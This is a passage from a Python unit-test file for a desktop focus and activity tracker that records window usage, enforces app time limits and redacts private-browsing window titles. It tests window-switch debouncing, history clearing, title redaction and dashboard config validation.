        self.assertEqual(series[0]["workSec"], 1800)
        self.assertEqual(series[1]["date"], "2026-05-11")
        self.assertEqual(series[1]["workSec"], 2100)
        self.assertEqual(series[1]["playSec"], 600)

        # query_insights
        insights = self.store.query_insights(days=7, now_ts=now_ts, ml_model=self.model)
        self.assertEqual(len(insights["peakHours"]), 24)
        self.assertEqual(insights["peakHours"][9]["workSec"], 2100)
        self.assertEqual(insights["peakHours"][9]["playSec"], 600)
        self.assertGreater(insights["peakHours"][9]["productivityPct"], 70.0)

        self.assertEqual(len(insights["distractionTriggers"]), 1)
        self.assertEqual(insights["distractionTriggers"][0]["title"], "Random Vlog - YouTube")
        self.assertEqual(insights["distractionTriggers"][0]["count"], 1)

        streaks = insights["streaks"]
        self.assertEqual(streaks["totalSessions"], 3)
        self.assertAlmostEqual(streaks["longestFocusMin"], 30.0)
        self.assertAlmostEqual(streaks["currentStreakMin"], 15.0)

        # reviewQueue includes unlabeled YouTube tab
        self.assertEqual(len(insights["reviewQueue"]), 1)
        self.assertEqual(insights["reviewQueue"][0]["title"], "Random Vlog - YouTube")

        # Labeling it removes it from reviewQueue and relabel_events updates past spans
        self.model.train_example("brave-browser", "Random Vlog - YouTube", "work", source="user")
        updated = self.store.relabel_events("brave-browser", "Random Vlog - YouTube", "productivity")
        self.assertEqual(updated, 1)

        insights_after = self.store.query_insights(days=7, now_ts=now_ts, ml_model=self.model)
        self.assertEqual(insights_after["reviewQueue"], [])

        timeline_after = self.store.query_timeline(day2_morning, now_ts)
        self.assertEqual(timeline_after[1]["group"], "work")
        self.assertEqual(timeline_after[1]["category"], "Focus > AI Learned")


class TestDaemonDwellDebounce(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.cfg_path = Path(self.tmp.name) / "config.json"
        self.db_path = Path(self.tmp.name) / "activity.db"
        self.daemon_mod = _load_daemon_module()
        _enforcing(self.cfg_path)
        self.daemon = self.daemon_mod.FocusGuardDaemon(
            config_path=self.cfg_path,
            db_path=self.db_path,
        )
        self.daemon.config["minDwellSeconds"] = 4
        # Always-active gaming block rule to verify pass-over does not trigger close/notify
        self.daemon.config["limits"] = [
            {
                "id": "gaming-always-block",
                "name": "Gaming Block",
                "enabled": True,
                "matchType": "category",
                "pattern": "^Chill > Gaming$",
                "mode": "block",
                "dailyMinutes": 0,
                "usePlayBank": False,
                "schedule": None,
                "action": "close",
            }
        ]

    def tearDown(self) -> None:
        self.daemon.selector.close()
        self.daemon.store.close()
        self.tmp.cleanup()

    def test_pass_over_does_not_record_or_block_and_dwell_commits(self) -> None:
        base = 1_700_000_000.0
        # Establish active VS Code session
        self.daemon.active_app = "code"
        self.daemon.active_title = "main.py"
        self.daemon.active_address = "addr-code"
        self.daemon._latest_address = "addr-code"
        self.daemon.span_start_ts = base
        self.daemon._refresh_classification(base)

        with (
            mock.patch.object(self.daemon_mod, "_emit"),
            mock.patch.object(self.daemon_mod, "_close_window", return_value=True) as mock_close,
            mock.patch.object(self.daemon_mod, "_send_notification") as mock_notify,
        ):
            # Pass over Steam at t+10s for 1s, then return to VS Code at t+11s
            self.assertFalse(self.daemon._handle_hypr_line("activewindowv2>>addr-steam", now_ts=base + 10.0))
            self.assertFalse(self.daemon._handle_hypr_line("activewindow>>steam,Steam", now_ts=base + 10.0))
            self.assertIsNotNone(self.daemon.pending_window)
            self.assertEqual(self.daemon.active_app, "code")
            self.assertEqual(self.daemon.active_title, "main.py")

            # Before minDwellSeconds elapses, commit does nothing and limits do not fire
            self.assertFalse(self.daemon._commit_pending_window(base + 11.0))
            self.daemon._evaluate_limits(base + 11.0)
            mock_close.assert_not_called()
            mock_notify.assert_not_called()

            # Return to VS Code at t+11.5s -> pending cancelled, VS Code span uninterrupted
            self.assertFalse(self.daemon._handle_hypr_line("activewindowv2>>addr-code", now_ts=base + 11.5))
            self.assertFalse(self.daemon._handle_hypr_line("activewindow>>code,main.py", now_ts=base + 11.5))
            self.assertIsNone(self.daemon.pending_window)
            self.assertEqual(self.daemon.span_start_ts, base)

            # No spans flushed yet (VS Code span still in-flight, no Steam span recorded)
            rows = self.daemon.store._conn.execute("SELECT * FROM spans").fetchall()
            self.assertEqual(len(rows), 0)

            # Switch to YouTube tab at t+20s, then move to Steam at t+22s -> resets seenAt to t+22s
            self.assertFalse(
                self.daemon._handle_hypr_line("activewindow>>brave-browser,Funny Cats - YouTube", now_ts=base + 20.0)
            )
            self.assertEqual(self.daemon.pending_window["seenAt"], base + 20.0)
            self.assertFalse(self.daemon._handle_hypr_line("activewindowv2>>addr-steam", now_ts=base + 22.0))
            self.assertFalse(self.daemon._handle_hypr_line("activewindow>>steam,Steam", now_ts=base + 22.0))
            self.assertEqual(self.daemon.pending_window["seenAt"], base + 22.0)

            # At t+25s (only 3s since t+22s) -> still not committed
            self.assertFalse(self.daemon._commit_pending_window(base + 25.0))
            self.assertEqual(self.daemon.active_app, "code")

            # At t+26s (4s since t+22s) -> commits switch!
            self.assertTrue(self.daemon._commit_pending_window(base + 26.0))
            self.assertIsNone(self.daemon.pending_window)
            self.assertEqual(self.daemon.active_app, "steam")
            self.assertEqual(self.daemon.active_title, "Steam")
            self.assertEqual(self.daemon.active_address, "addr-steam")
            self.assertEqual(self.daemon.active_category, "Chill > Gaming")
            self.assertEqual(self.daemon.span_start_ts, base + 22.0)

            # Previous VS Code span was flushed ending at pending["seenAt"] (base + 22.0)
            rows = self.daemon.store._conn.execute("SELECT app, start_ts, end_ts FROM spans").fetchall()
            self.assertEqual(len(rows), 1)
            self.assertEqual(rows[0]["app"], "code")
            self.assertAlmostEqual(rows[0]["start_ts"], base)
            self.assertAlmostEqual(rows[0]["end_ts"], base + 22.0)

            # Now evaluating limits triggers block enforcement on Steam
            self.daemon._evaluate_limits(base + 26.0)
            mock_close.assert_called_once_with("addr-steam", None)
            mock_notify.assert_called_once()

    def test_spinning_titles_do_not_hide_a_window_switch(self) -> None:
        base = 1_700_000_000.0
        with mock.patch.object(self.daemon_mod, "_emit"), mock.patch.object(
            self.daemon_mod, "_query_initial_title", return_value=""
        ):
            for leaving, entering in ((True, False), (False, True)):
                with self.subTest(leaving=leaving):
                    self.daemon.pending_window = None
                    self.daemon.active_app, self.daemon.active_title = "foot", "spin"
                    self.daemon.active_address = "aa"
                    self.daemon.span_start_ts = base
                    self.daemon._handle_hypr_line("activewindow>>code,main.py", now_ts=base + 5.0)
                    self.daemon._handle_hypr_line("activewindowv2>>bb", now_ts=base + 5.0)
                    for i in range(12):
                        now = base + 6.0 + i
                        addr = "aa" if leaving else "bb"
                        self.daemon._handle_hypr_line(f"windowtitlev2>>{addr},spin {i}", now_ts=now)
                        self.daemon._commit_pending_window(now)
                    self.assertEqual(self.daemon.active_app, "code")
                    self.assertEqual(self.daemon.active_address, "bb")

    def test_a_window_opened_just_before_leaving_is_not_forgotten(self) -> None:
        base = 1_700_000_000.0
        self.daemon.active_app, self.daemon.active_title = "code", "main.py"
        self.daemon.span_start_ts = base
        self.daemon._refresh_classification(base)
        with mock.patch.object(self.daemon_mod, "_emit"), \
                mock.patch.object(self.daemon_mod, "_close_window") as close, \
                mock.patch.object(self.daemon_mod, "_send_notification") as notify:
            self.daemon._handle_hypr_line("activewindow>>steam,Steam", now_ts=base + 5.0)
            self.daemon._handle_command({"cmd": "afk", "afk": True})
            self.assertTrue(self.daemon.is_afk)
            self.assertTrue(self.daemon._commit_pending_window(base + 9.0))
            self.assertEqual(self.daemon.active_app, "steam")
            self.daemon._evaluate_limits(base + 9.0)
            close.assert_not_called()
            notify.assert_not_called()

    def test_losing_the_focus_to_the_lock_screen_keeps_the_window(self) -> None:
        base = 1_700_000_000.0
        self.daemon.active_app, self.daemon.active_title = "code", "main.py"
        self.daemon.span_start_ts = base
        self.daemon._refresh_classification(base)
        with mock.patch.object(self.daemon_mod, "_emit"):
            self.daemon._handle_hypr_line("activewindow>>,", now_ts=base + 5.0)
            self.daemon._handle_command({"cmd": "afk", "afk": True})
        self.assertIsNone(self.daemon.pending_window)
        self.assertEqual(self.daemon.active_app, "code")

    def test_status_refreshes_only_while_time_is_counting(self) -> None:
        self.daemon.is_afk = False
        self.daemon.active_group = "play"
        self.daemon.last_status_ts = 1000.0
        self.assertEqual(self.daemon._next_status_wakeup(1010.0), 50.0)
        self.assertEqual(self.daemon._next_status_wakeup(1100.0), 0.0)
        self.daemon.active_group = "neutral"
        self.assertIsNone(self.daemon._next_status_wakeup(1010.0))
        self.daemon.active_group = "work"
        self.daemon.is_afk = True
        self.assertIsNone(self.daemon._next_status_wakeup(1010.0))


class TestClearHistory(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.db_path = Path(self.tmp.name) / "activity.db"
        self.store = ActivityStore(self.db_path)

    def tearDown(self) -> None:
        self.store.close()
        self.tmp.cleanup()

    def test_clear_history_today_and_all(self) -> None:
        yesterday = dt.datetime(2026, 5, 10, 14, 0, 0).timestamp()
        today_am = dt.datetime(2026, 5, 11, 9, 0, 0).timestamp()
        today_pm = dt.datetime(2026, 5, 11, 15, 0, 0).timestamp()
        now_ts = dt.datetime(2026, 5, 11, 16, 0, 0).timestamp()

        self.store.record_span(yesterday, yesterday + 600, "code", "old.py", "Focus > Coding", "work", False)
        self.store.record_span(today_am, today_am + 600, "code", "a.py", "Focus > Coding", "work", False)
        self.store.record_span(today_pm, today_pm + 300, "steam", "Steam", "Chill > Gaming", "play", False)

        # Clear today only -> removes 2 spans, keeps yesterday's 1 span
        deleted_today = self.store.clear_history("today", now_ts=now_ts)
        self.assertEqual(deleted_today, 2)
        remaining = self.store._conn.execute("SELECT title FROM spans").fetchall()
        self.assertEqual([r["title"] for r in remaining], ["old.py"])

        # Clear all -> removes remaining 1 span
        deleted_all = self.store.clear_history("all")
        self.assertEqual(deleted_all, 1)
        count = self.store._conn.execute("SELECT COUNT(*) FROM spans").fetchone()[0]
        self.assertEqual(count, 0)


class TestPrivateWindowRedaction(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.cfg_path = Path(self.tmp.name) / "config.json"
        self.db_path = Path(self.tmp.name) / "activity.db"
        self.cfg = load_default_config(PLUGIN_DIR / "default-config.json")

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_is_private_window_and_redact_helpers(self) -> None:
        cfg_on = {"privacy": {"redactPrivateWindows": True}}
        cfg_off = {"privacy": {"redactPrivateWindows": False}}

        private_cases = [
            ("brave-browser", "Secret Page - Brave (Incognito)"),
            ("firefox", "Secret - Mozilla Firefox Private Browsing"),
            ("microsoft-edge", "Secret - Microsoft Edge InPrivate"),
            ("chromium", "Secret - Incognito"),
            ("torbrowser", "Tor Browser"),
        ]
        for app, title in private_cases:
            self.assertTrue(is_private_window(app, title), f"Expected private: {app} / {title}")
            redacted, was_redacted = redact_title_if_private(app, title, cfg_on)
            self.assertEqual(redacted, PRIVATE_WINDOW_TITLE)
            self.assertTrue(was_redacted)

            preserved, was_redacted_off = redact_title_if_private(app, title, cfg_off)
            self.assertEqual(preserved, title)
            self.assertFalse(was_redacted_off)

        # Normal Brave tab is not private and not redacted
        self.assertFalse(is_private_window("brave-browser", "GitHub - Brave"))
        normal_title, normal_redacted = redact_title_if_private("brave-browser", "GitHub - Brave", cfg_on)
        self.assertEqual(normal_title, "GitHub - Brave")
        self.assertFalse(normal_redacted)

    def test_classifier_private_window_skips_ml(self) -> None:
        clf = Classifier(self.cfg["categories"], self.cfg.get("studyKeywords", []))
        mock_ml = mock.MagicMock()
        cat, grp, src, ml_grp, conf = clf.classify_detailed(
            "brave-browser",
            PRIVATE_WINDOW_TITLE,
            ml_model=mock_ml,
            ml_config=self.cfg["ml"],
        )
        self.assertEqual((cat, grp, src, ml_grp, conf), ("Private Browsing", "neutral", "privacy", None, 0.0))
        mock_ml.predict.assert_not_called()

    def test_daemon_redacts_before_db_and_skips_ml_training(self) -> None:
        daemon_mod = _load_daemon_module()
        daemon = daemon_mod.FocusGuardDaemon(
            config_path=self.cfg_path,
            db_path=self.db_path,
        )
        daemon.config["minDwellSeconds"] = 0
        try:
            emitted = []
            base = 1_700_000_000.0
            with mock.patch.object(daemon_mod, "_emit", side_effect=emitted.append):
                daemon._handle_hypr_line("activewindowv2>>priv1", now_ts=base)
                daemon._handle_hypr_line(
                    "activewindow>>brave-browser,Secret Page - Brave (Incognito)",
                    now_ts=base,
                )
                self.assertEqual(daemon.active_title, PRIVATE_WINDOW_TITLE)
                self.assertEqual(daemon.active_category, "Private Browsing")
                self.assertEqual(daemon.active_group, "neutral")

                # Title update inside private window stays redacted
                daemon._handle_hypr_line(
                    "windowtitlev2>>priv1,Another Secret - Brave (Incognito)",
                    now_ts=base + 5.0,
                )
                self.assertEqual(daemon.active_title, PRIVATE_WINDOW_TITLE)

                # Flush span to SQLite and check stored values
                daemon._flush_span(base + 30.0)
                rows = daemon.store._conn.execute(
                    "SELECT app, title, category, group_name FROM spans"
                ).fetchall()
                self.assertEqual(len(rows), 1)
                self.assertEqual(rows[0]["app"], "brave-browser")
                self.assertEqual(rows[0]["title"], PRIVATE_WINDOW_TITLE)
                self.assertEqual(rows[0]["category"], "Private Browsing")
                self.assertEqual(rows[0]["group_name"], "neutral")

                # Explicit window override and app_override must NOT train PersonalClassifier
                daemon._handle_command({"cmd": "override", "group": "work"})
                self.assertEqual(daemon.ml_model.stats()["totalExamples"], 0)

                daemon._handle_command(
                    {"cmd": "app_override", "app": "brave-browser", "group": "work", "minutes": 30}
                )
                self.assertEqual(daemon.ml_model.stats()["totalExamples"], 0)

                # Emitted status never leaks raw title
                self.assertTrue(emitted)
                for msg in emitted:
                    self.assertNotIn("Secret Page", json.dumps(msg))
                    self.assertNotIn("Another Secret", json.dumps(msg))
        finally:
            daemon.selector.close()
            daemon.store.close()

    def test_private_window_stays_redacted_after_its_first_title(self) -> None:
        for dwell in (0, 3):
            with self.subTest(dwell=dwell):
                daemon_mod = _load_daemon_module()
                daemon = daemon_mod.FocusGuardDaemon(
                    config_path=self.cfg_path, db_path=Path(self.tmp.name) / f"d{dwell}.db"
                )
                daemon.config["minDwellSeconds"] = dwell
                opened_as = {"aa": "New Private Tab - Brave", "bb": "GitHub - Brave"}
                base = 1_700_000_000.0
                try:
                    with mock.patch.object(daemon_mod, "_emit"), mock.patch.object(
                        daemon_mod, "_query_initial_title", side_effect=lambda a: opened_as.get(a, "")
                    ):
                        steps = [
                            ("activewindow>>brave-browser,Secret Page - Brave", "activewindowv2>>aa", PRIVATE_WINDOW_TITLE),
                            ("windowtitlev2>>aa,Other Secret - Brave", None, PRIVATE_WINDOW_TITLE),
                            ("activewindow>>brave-browser,GitHub - Brave", "activewindowv2>>bb", "GitHub - Brave"),
                            ("activewindow>>brave-browser,Secret Page - Brave", "activewindowv2>>aa", PRIVATE_WINDOW_TITLE),
                            ("activewindow>>kitty,bash", "activewindowv2>>cc", "bash"),
                        ]
                        now = base
                        daemon.span_start_ts = base
                        for first, second, expected in steps:
                            now += 10.0
                            daemon._handle_hypr_line(first, now_ts=now)
                            if second:
                                daemon._handle_hypr_line(second, now_ts=now)
                            daemon._commit_pending_window(now + 5.0)
                            self.assertEqual(daemon.active_title, expected)
                        daemon._flush_span(now + 20.0)
                        titles = [r[0] for r in daemon.store.conn.execute("SELECT title FROM spans")]
                        self.assertIn(PRIVATE_WINDOW_TITLE, titles)
                        self.assertFalse([t for t in titles if "Secret" in t])
                        daemon._handle_hypr_line("closewindow>>aa", now_ts=now + 21.0)
                        self.assertNotIn("aa", daemon.private_windows)
                finally:
                    daemon.selector.close()
                    daemon.store.close()

    def test_private_window_edge_cases(self) -> None:
        daemon_mod = _load_daemon_module()
        daemon = daemon_mod.FocusGuardDaemon(config_path=self.cfg_path, db_path=self.db_path)
        opened_as = {"nn": "GitHub - Brave", "pp": "New Private Tab - Brave"}
        answers = {"ok": True}
        lookup = lambda a: opened_as.get(a) if answers["ok"] else None  # noqa: E731
        try:
            with mock.patch.object(daemon_mod, "_emit"), mock.patch.object(
                daemon_mod, "_query_initial_title", side_effect=lookup
            ):
                # Reading about private windows hides that title, not the window.
                self.assertEqual(daemon._redact("brave-browser", "Open a private window - Brave", "nn"), PRIVATE_WINDOW_TITLE)
                self.assertEqual(daemon._redact("brave-browser", "News - Brave", "nn"), "News - Brave")
                daemon._redact("brave-browser", "new incognito window not opening - Google Search - Brave", "nn")
                self.assertEqual(daemon._redact("brave-browser", "News - Brave", "nn"), "News - Brave")
                self.assertTrue(is_private_window("mullvad-browser", "New Private Tab"))
                # A failed lookup is retried instead of remembered as "not private".
                answers["ok"] = False
                daemon._redact("brave-browser", "Secret - Brave", "pp")
                self.assertNotIn("pp", daemon.private_windows)
                answers["ok"] = True
                self.assertEqual(daemon._redact("brave-browser", "Secret - Brave", "pp"), PRIVATE_WINDOW_TITLE)
                endless = "x" * 5000
                self.assertEqual(daemon._redact("brave-browser", endless, "ll"), endless[:focusguard_core.MAX_TITLE])
                # Turning the setting on hides the title already on screen.
                daemon.active_app, daemon.active_title, daemon.active_address = "brave-browser", "Secret - Brave", "pp"
                daemon._redact_current()
                self.assertEqual(daemon.active_title, PRIVATE_WINDOW_TITLE)
                # Normal -> private -> normal within the dwell time keeps the right address.
                base = 1_700_000_000.0
                daemon.config["minDwellSeconds"] = 3
                daemon.active_title, daemon.active_address = "GitHub - Brave", "nn"
                for i, line in enumerate((
                    "activewindow>>brave-browser,Secret - Brave", "activewindowv2>>pp",
                    "activewindow>>brave-browser,News - Brave", "activewindowv2>>nn",
                )):
                    daemon._handle_hypr_line(line, now_ts=base + i * 0.2)
                self.assertEqual(daemon.pending_window["address"], "nn")
                self.assertEqual(daemon.pending_window["title"], "News - Brave")
        finally:
            daemon.selector.close()
            daemon.store.close()

    def test_bad_config_lists_count_as_empty_and_stay_as_written(self) -> None:
        self.cfg_path.write_text(json.dumps({"categories": 5, "limits": None}), encoding="utf-8")
        cfg = ensure_config(self.cfg_path, PLUGIN_DIR / "default-config.json")
        self.assertEqual((cfg["categories"], cfg["limits"]), (5, None))
        self.assertEqual((objects_in(cfg["categories"]), good_limits(cfg)), ([], []))

    def test_query_insights_excludes_private_window_from_review_queue(self) -> None:
        store = ActivityStore(self.db_path)
        try:
            now_ts = dt.datetime(2026, 5, 11, 14, 0, 0).timestamp()
            store.record_span(
                now_ts - 600,
                now_ts - 300,
                "brave-browser",
                PRIVATE_WINDOW_TITLE,
                "Private Browsing",
                "neutral",
                False,
            )
            store.record_span(
                now_ts - 300,
                now_ts - 60,
                "brave-browser",
                "Funny Cats - YouTube",
                "Chill > Video",
                "play",
                False,
            )
            insights = store.query_insights(days=7, now_ts=now_ts)
            titles = [item["title"] for item in insights["reviewQueue"]]
            self.assertNotIn(PRIVATE_WINDOW_TITLE, titles)
            self.assertIn("Funny Cats - YouTube", titles)
        finally:
            store.close()

    def test_dashboard_coach_validation_partial_save_and_theme(self) -> None:
        dash = _load_dashboard_module()
        base = load_default_config(PLUGIN_DIR / "default-config.json")
        self.assertIsNone(dash._validate_config_payload(base))
        for bad in ({"focusMinutes": 4}, {"breakMinutes": 61}, {"nudgeEnabled": 1}, {"standMinutes": 20.5}):
            self.assertIsNotNone(dash._validate_config_payload({**base, "coach": bad}), bad)

        sent, saved = [], []
        handler = mock.Mock(_send_json=sent.append)
        with mock.patch.object(dash, "ensure_config", return_value=json.loads(json.dumps(base))), mock.patch.object(
            dash, "save_config", side_effect=saved.append
        ):
            dash.DashboardRequestHandler._handle_config_save(handler, {"changes": {"coach": {"nudgeMinutes": 45}}})
        self.assertEqual(saved[0]["coach"], {**base["coach"], "nudgeMinutes": 45})
        self.assertEqual(saved[0]["categories"], base["categories"])

        theme = Path(self.tmp.name) / "colors.toml"
        theme.write_text('background = "#1a1b26"\nforeground = "#a9b1d6"\nmuted = "#32344a"\n', encoding="utf-8")
        self.assertNotEqual(dash.load_omarchy_theme(theme)["muted"], "#32344a")

    def test_dashboard_validates_privacy_config(self) -> None:
        dash = _load_dashboard_module()
        valid_cfg = load_default_config(PLUGIN_DIR / "default-config.json")
        self.assertIsNone(dash._validate_config_payload(valid_cfg))

        bad_obj = dict(valid_cfg, privacy="yes")
        self.assertIsNotNone(dash._validate_config_payload(bad_obj))

        bad_flag = dict(valid_cfg, privacy={"redactPrivateWindows": "true"})
        self.assertIsNotNone(dash._validate_config_payload(bad_flag))


if __name__ == "__main__":
    unittest.main()
